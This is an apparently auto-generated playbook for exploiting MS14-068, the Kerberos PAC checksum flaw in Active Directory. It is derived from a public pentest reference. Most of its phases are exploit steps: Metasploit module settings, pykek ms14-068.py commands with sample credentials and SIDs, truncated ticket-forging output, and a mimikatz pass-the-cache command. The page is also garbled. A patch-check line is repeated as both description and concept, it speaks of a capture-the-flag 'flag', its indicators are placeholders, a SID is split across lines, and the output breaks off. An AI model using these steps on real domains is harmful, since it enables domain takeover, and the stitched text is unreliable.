# MS14-068 Checksum Validation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-027DA39BF3AB6DEA`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/CVE/MS14-068.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/CVE/MS14-068.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Ensure the DCPromo process includes a patch QA step before running DCPromo that checks for installation of KB3011780. The quick and easy way to perform this check is with PowerShell: get-hotfix 3011780

## Concept

Ensure the DCPromo process includes a patch QA step before running DCPromo that checks for installation of KB3011780. The quick and easy way to perform this check is with PowerShell: get-hotfix 3011780

## Objective

Reproduce the documented solution for MS14-068 Checksum Validation and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file, john, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
Doc: https://github.com/gentilkiwi/kekeo/wiki/ms14068
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
Metasploit: auxiliary/admin/kerberos/ms14_068_kerberos_checksum
   Name      Current Setting                                Required  Description
   ----      ---------------                                --------  -----------
   DOMAIN    LABDOMAIN.LOCAL                                yes       The Domain (upper case) Ex: DEMO.LOCAL
   PASSWORD  P@ssw0rd                                       yes       The Domain User password
   RHOSTS    {target_ip}                                    yes       The target address range or CIDR identifier
   RPORT     88                                             yes       The target port
   Timeout   10                                             yes       The TCP timeout to establish connection and read data
   USER      lambda                                         yes       The Domain User
   USER_SID  S-1-5-21-297520375-2634728305-5197346142-1106  yes       The Domain User SID, Ex: S-1-5-21-1755879683-3641577184-3486455962-1000
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** # Alternative download: https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS14-068/pykek
$ git clone https://github.com/SecWiki/windows-kernel-exploits
$ python ./ms14-068.py -u @ -s  -d  -p 
$ python ./ms14-068.py -u darthsidious@lab.adsecurity.org -p TheEmperor99! -s S-1-5-21-1473643419-774954089-2222329127-1110 -d adsdc02.lab.adsecurity.org
$ python ./ms14-068.py -u john.smith@pwn3d.local -s S-1-5-21-2923581646-3335815371-2872905324-1107 -d {target_ip}
$ python ms14-068.py -u user01@metasploitable.local -d msfdc01.metasploitable.local -p Password1 -s S-1-5-21-2928836948-3642677517-2073454066
-1105
  [+] Building AS-REQ for msfdc01.metasploitable.local... Done!
  [+] Sending AS-REQ to msfdc01.metasploitable.local... Done!
  [+] Receiving AS-REP from msfdc01.metasploitable.local... Done!
  [+] Parsing AS-REP from msfdc01.metasploitable.local... Done!
  [+] Building TGS-REQ for msfdc01.metasploitable.local... Done!
  [+] Sending TGS-REQ to msfdc01.metasploitable.local... Done!
  [+] Receiving TGS-REP from msfdc01.metasploitable.local... Done!
  [+] Parsing TGS-REP from msfdc01.metasploitable.local...

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
mimikatz.exe "kerberos::ptc c:\temp\TGT_darthsidious@lab.adsecurity.org.ccache"
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/CVE/MS14-068.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/CVE/MS14-068.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
